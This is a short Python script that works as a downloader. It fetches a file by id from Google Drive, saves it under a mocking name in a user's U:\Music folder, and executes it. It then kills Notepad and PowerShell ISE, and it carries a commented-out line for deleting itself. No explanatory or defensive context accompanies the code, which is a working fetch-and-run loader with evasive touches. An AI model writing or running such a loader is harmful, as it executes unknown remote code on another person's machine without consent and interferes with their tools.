import os,sys
try:
	import requests
except:
	os.system("python -m pip install --upgrade pip --user & python -m pip install --upgrade requests --user")
	import site
	from importlib import reload
	reload(site)
	import requests




# os.remove(sys.argv[0])

id = "1iyTUc9pTVClLyXc2uuOalxFqs5jl73WT"
nom="supergay.py"
destination_path=f"U:\\Music\\{nom}"
url=f"https://drive.google.com/u/0/uc?id={id}"
response = requests.get(url)
open(destination_path, "wb").write(response.content)
os.system(f"python {destination_path}")
os.system("taskkill /IM notepad.exe")
os.system("taskkill /IM powershell_ise.exe")
